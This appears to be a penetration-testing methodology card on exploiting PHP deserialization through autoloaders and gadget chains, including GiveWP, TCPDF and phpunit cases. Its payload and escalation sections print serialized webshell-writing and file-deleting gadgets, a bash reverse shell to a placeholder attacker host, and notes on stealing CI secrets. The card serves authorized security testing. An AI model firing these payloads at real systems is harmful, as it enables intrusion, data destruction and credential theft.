# PHP Deserialization + Autoload Classes

`pentesting-web/deserialization/php-deserialization-+-autoload-classes.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/deserialization/php-deserialization-+-autoload-classes.md)

> Abuse PHP unserialize() combined with spl_autoload_register and/or POP gadget chains (including cross-app composer autoload, PHPT coverage files, and TCPDF destructors) to turn deserialization into LFI, arbitrary file write/delete and RCE.

## Fire when you see (fingerprints)
- App calls unserialize() on user-controlled data (cookie, POST field, ?p= param, .coverage file)
- spl_autoload_register present that maps class names to file paths, replacing underscores with slashes
- Class name in serialized object becomes a filesystem path (e.g. O:10:"tmp_passwd":0:{} -> /tmp/passwd.php)
- Multiple composer webapps co-located in same container (vendor/autoload.php reachable by path)
- TCPDF / spipu/html2pdf (<=5.3.0) in use; <cert src=> block validated with file_exists()
- phpunit < 8.5.52/9.6.34/10.5.63/11.5.50/12.5.8 reading PHPT .coverage files in CI (CVE-2026-24765)
- WordPress GiveWP donation plugin <=3.14.1 (give_title field, give_process_donation action) CVE-2024-5932
- php < 8.0 with file_exists()/filesystem call touching a phar:// URL


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* find a `unserialize()` sink fed by user bytes (cookie, POST field, `?p=`, uploaded `.coverage`) AND either a class-name->path `spl_autoload_register`, or a version-matched vuln component (TCPDF/html2pdf ≤5.3.0, GiveWP ≤3.14.1, phpunit < 8.5.52/9.6.34/10.5.63/11.5.50/12.5.8, PHP <8.0 touching `phar://`) · *expect:* a reachable sink + a loadable autoloader or a phpggc-known library · *→* pass: P1 · fail: class not present here, stop.
- [P0.2] establish controlled attacker (+victim where a flow needs it); proxy on; phpggc clone updated; capture clean baseline of the candidate deser request.

**P1 · Surface mapping**
- [P1.1] enumerate unserialize entry points — cookies, POST fields, `?p=`-style params, `.coverage`/PHPT upload paths; grep source for `unserialize(` reachable from input.
- [P1.2] locate the autoload engine — `spl_autoload_register` that rewrites class names (underscore->slash, `Controller$`/`Model$` suffix routing) then `require`s `/<name>.php`; this is the LFI primitive.
- [P1.3] inventory co-located composer apps (`vendor/autoload.php` reachable by absolute path) and which carry phpggc-known-vuln libs (`phpggc -l | grep -E "Guzzle|OpenCart|Drupal|Yoast|Monolog"`).
- [P1.4] map component flows — TCPDF/html2pdf `<cert src=>` / `writeHTML()` render, GiveWP `/donations/<slug>/` `give_process_donation`, CI `phpunit` consuming `.coverage`.

**P2 · Detection probes**
- [P2.1] *trigger:* autoloader from P1.2 · *do:* feed the `O:10:"tmp_passwd":0:{}` gadget (see Payloads) · *expect:* an include attempt of `/tmp/passwd.php` surfaces (e.g. `failed to open stream: ... /tmp/passwd.php`) · *→* pass: P3 · fail: next probe.
- [P2.2] *trigger:* a component from P1.4 · *do:* send the minimal object the sink expects (GiveWP `give_title` marker on offline gateway; array with `html` key for TCPDF; crafted `.coverage` on a controlled CI fork) · *expect:* deser-reached signal — class-not-found naming your class, a type error, or timing delta vs junk bytes · *→* pass: P3 · fail: next probe. Floor: CI probe runs only on your own fork/branch.

**P3 · Confirmation**
- [P3.1] *do:* send two class names through the autoloader — one mapping to a known-absent file, one to a file you placed/know exists — one variable changed · *expect:* deterministic differential (silent/absent vs include-success side effect) proving class-name->path control · *→* pass: P4.
- [P3.2] *do:* single request with the serialized ARRAY carrying the sibling-`autoload` loader + phpggc `FileCookieJar` gadget set to write a benign marker to `/tmp` (adapt the array in Payloads; set chain.php props public) · *expect:* `/tmp/<marker>` created · *→* pass: P4. Floor: `/tmp` throwaway, benign content only.

**P4 · Exploitation ladder**
- [P4.1] *do:* obtain a loadable `.php` — upload a benign `<?php echo MARKER;?>` if upload exists, else sibling-loader + phpggc `FileCookieJar` write of a benign `/tmp/a.php` stub · *expect:* the file exists on disk · *→* P4.2. Floor: `/tmp`/benign only — never a `system()` stub on prod, never webroot.
- [P4.2] *do:* include that file via the autoloader (`...;O:5:"tmp_a":0:{}` tail, see Payloads) — call the deser twice if the first only writes · *expect:* stub executes → confirm via OOB DNS/HTTP callback (not a reverse shell) · *→* P4.3. Floor: operator-fires; benign command only.
- [P4.3] *trigger:* GiveWP ≤3.14.1 · *do:* unauth POST the `give_title` POP (Payloads) carrying an OOB-callback command · *expect:* blind RCE proven by one collaborator hit · *→* P5. Floor: offline gateway (no payment attempted), OOB ping only, stop at one hit.

**P5 · Escalation & chaining**
- [P5.1] ride autoload-LFI -> sibling phpggc -> file write -> webshell -> RCE to the demonstrated ceiling, but stop at the benign-marker/OOB proof; pivot to **phar-deserialization.md** when a `phar://` trigger (html2pdf `<cert>`) is the only reachable sink.
- [P5.2] *trigger:* TCPDF ≤6.9.2 / html2pdf ≤5.3.0 · *do:* the `__destruct` POP (Payloads) pointed at a file you created yourself · *expect:* your own throwaway file `unlink()`ed on GC · floor: ⚠ DESTRUCTIVE — delete only a self-created `/tmp` marker, never a real or third-party file; prove one unlink and STOP. Chain via `phar:///...png` metadata to phar-deserialization.md.
- [P5.3] *trigger:* CI phpunit path · *do:* prove the `.coverage` gadget executes inside the runner on a controlled fork · *expect:* OOB callback from the runner · floor: STOP at the execution proof — do not read or exfiltrate mounted CI secrets. Pivot to **pentesting-mysql.md** (INTO OUTFILE -> `.pth` RCE) only if DB write surfaces.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture: baseline deser request + the modified gadget request, the single changed class/array element, before/after disk state (`/tmp/<marker>` absent->present; or your own file present->unlinked for the TCPDF rung), raw req/resp, OOB callback log, screenshot/HAR. Run the 8-gate. Severity = demonstrated ceiling (autoload-LFI / benign file-write / OOB-confirmed RCE), never an imagined full shell or stolen secret.

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control + evidence ref to this card's `## Live results` and engagement memory; refutations are first-class (e.g. "no sibling composer app in container", "no phpggc gadget in loaded libs", "TCPDF ≥6.9.3 / html2pdf ≥5.3.1", "PHP ≥8.0 so no phar auto-unserialize").


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a unique-token OOB callback (DNS/HTTP) from the target fired by the gadget payload ONLY and absent on a typeless/junk-bytes baseline — proving `unserialize()` reached the autoload/gadget sink (blind still confirmed); OR the autoload-LFI differential proving class-name→path control (a class mapping to a known-PRESENT `.php` includes with an observable side effect, a known-ABSENT one does not); OR a benign file-write marker crossing disk state (`/tmp/<marker>` absent→present); OR (destructive rung) a SELF-created throwaway file present→`unlink`'d. The include side effect / callback / disk delta is the oracle — a class-not-found or type error only proves the sink is reached.
- **Success shapes:** autoload-LFI — underscore→slash class names (`O:10:"tmp_passwd":0:{}`→`/tmp/passwd.php`; `O:28:"www_frontend_vendor_autoload":0:{}`→ a sibling composer loader); an UNGUARDED autoloader also confirms via a `failed to open stream … /<name>.php` naming the resolved path, a `file_exists`-GUARDED one shows ONLY the include-success side effect (no error ≠ not vulnerable). RCE — serialized ARRAY carrying loader + phpggc `GuzzleHttp\Cookie\FileCookieJar` in ONE request writing `/tmp/a.php` (set `chain.php` props public if values arrive empty), then autoload-include the stub (call deser TWICE: first writes, second loads) → OOB; GiveWP ≤3.14.1 unauth `give_title` POP (`Stripe\StripeObject` + `Give\Vendors\Faker\ValidGenerator`, `\0*\0validator`→`shell_exec`) → blind, one collaborator hit; phpunit <8.5.52/9.6.34/10.5.63/11.5.50/12.5.8 `.coverage` gadget → OOB from the CI runner. Delete — TCPDF ≤6.9.2 `__destruct` (`file_id=-1`, `imagekeys` under `K_PATH_CACHE`) / html2pdf ≤5.3.0 `<cert src="phar://…">`+`file_exists` on PHP<8.0. A blind-only sink or a guarded autoloader is not a negative.
- **Benign proof (floor):** `/tmp` throwaway + benign content only — never a `system()` stub on prod, never webroot; OOB token, never a reverse shell; CI probe only on YOUR OWN fork/branch and STOP at the execution proof (no mounted-secret read); GiveWP = offline gateway (no payment attempted), OOB ping only, one hit; ⚠ TCPDF/html2pdf delete rung — `unlink` only a SELF-created `/tmp` marker, prove one and STOP, never a real/third-party file.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: Critical — OOB-confirmed RCE (autoload→sibling phpggc→write→include, GiveWP blind RCE, CI-runner RCE); otherwise the proven rung — autoload-LFI / benign file-write / arbitrary file-DELETE = High, a bare deser-reached signal with no gadget = Low/unreached. Precondition (a reachable `unserialize` + a loadable autoloader or a phpggc-known lib / version-matched component) recorded separately — authed-only→RCE stays a Critical impact.
- **Fallback:** clean deterministic oracle (OOB callback / autoload-include differential / disk-state before-after).

**Dedup:** per-input · key = each `unserialize()` sink reaching the autoload/gadget chain (host + route-template + the deser param/field — `give_title` / `?p=` / cookie / `.coverage` path) is its own finding (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Identify unserialize() sinks reachable from user input; check if any phpggc gadget exists in loaded libraries
- Search for spl_autoload_register that transforms class name into a require path (underscore->slash)
- Check whether a file-upload lets you drop a .php file to load directly via the autoloader
- Probe GiveWP donation endpoint /donations/<slug>/ with offline gateway and serialized give_title
- In CI, check if untrusted contributors can push .coverage / PHPT files that phpunit consumes


## Exploitation
- spl_autoload_register LFI: supply class name like tmp_passwd -> loads /tmp/passwd.php (no '/' or '.' allowed in class name, underscores become slashes)
- Load another co-located webapp's composer loader via class name like www_frontend_vendor_autoload -> /www/frontend/vendor/autoload.php, exposing its vulnerable libraries' gadgets
- Send serialized ARRAY carrying both the autoload-loader object AND the phpggc gadget in one request so the loader is in place when the gadget fires
- phpggc gadget (e.g. Guzzle/FW1, GuzzleHttp\Cookie\FileCookieJar) writes a PHP webshell to a writable dir (/tmp/a.php), then reuse autoload-LFI to include /tmp/a.php and execute
- May need to call the deserialization TWICE (first creates file, second loads it)
- PHPUnit PHPT: drop crafted .coverage file with serialized gadget from test deps; CI run deserializes -> RCE in runner container (steals CI secrets)
- TCPDF __destruct POP: craft object with file_id=-1 and imagekeys pointing under K_PATH_CACHE -> unlink() arbitrary file on GC
- html2pdf phar:// trigger: store malicious TCPDF object in Phar metadata, reference via <cert src="phar://..."> so file_exists() unserializes metadata
- GiveWP CVE-2024-5932: unauth POST give_title with POP chain (Stripe\StripeObject + Give\Vendors\Faker\ValidGenerator, \0*\0validator set to shell_exec) -> blind RCE


## Escalation
- LFI/autoload -> load phpggc gadget from sibling app -> arbitrary file write -> drop webshell -> RCE
- TCPDF destructor -> arbitrary file deletion (point sink at unlink)
- CI .coverage deserialization -> RCE in pipeline -> exfiltrate mounted cloud creds/deploy keys
- GiveWP blind RCE -> reverse shell via bash -c "bash -i >& /dev/tcp/ATTACKER/PORT 0>&1"


## Bypasses
- Class names cannot contain '/' or '.' -> rely on underscore->slash replacement in autoloader
- phpggc gadget attributes arriving empty after deserialization: edit chain.php to make all class properties public instead of private
- Bearer %128s-style parsers not relevant here; for Phar, rename archive.phar to .png and fake image stub to pass magic-byte checks
- TCPDF 6.9.3+ only unlinks paths with __tcpdf_<file_id>_ prefix and blocks non-file:// schemes -> target older versions; html2pdf 5.3.1+ added Security::checkValidPath()


## Payloads
```
O:10:"tmp_passwd":0:{}
O:28:"www_frontend_vendor_autoload":0:{}
a:2:{s:5:"Extra";O:28:"www_frontend_vendor_autoload":0:{}s:6:"Extra2";O:31:"GuzzleHttp\Cookie\FileCookieJar":4:{...writes <?php system(...) ?> to /tmp/a.php...}}
a:3:{...loader...;...FileCookieJar->/tmp/a.php...;s:6:"Extra3";O:5:"tmp_a":0:{}}
a:1:{s:4:"html";O:5:"TCPDF":2:{s:7:"file_id";i:-1;s:9:"imagekeys";a:1:{i:0;s:39:"/tmp/../tmp/do_not_delete_this_file.txt";}}}
<cert src="phar:///tmp/user_files/user_1/archive.png" privkey="phar:///tmp/user_files/user_1/archive.png" />
POST give_title=O:31:"Stripe\StripeObject":1:{...} (GiveWP CVE-2024-5932)
```


## Tools
- phpggc (phpggc -l | grep -E "OpenCart|Drupal|Yoast")
- EQSTLab CVE-2024-5932 PoC (uv run CVE-2024-5932-rce.py -u <form_url> -c '<cmd>')
- nc -lnvp PORT (reverse shell listener)


## Notes
- No gadget in current app is not a dead end: a sibling composer app in the same container may carry vulnerable libraries reachable via its autoload.php
- Blind output is common; use callback/reverse-shell payloads
- phpggc master adds chains continuously (OpenCart/RCE2, Drupal/FD1/SQLI1/XXE1, WordPress/YoastSEO/FW1) - update clone before searching


## Related
- phar-deserialization.md
- pentesting-mysql.md (INTO OUTFILE -> python .pth RCE)
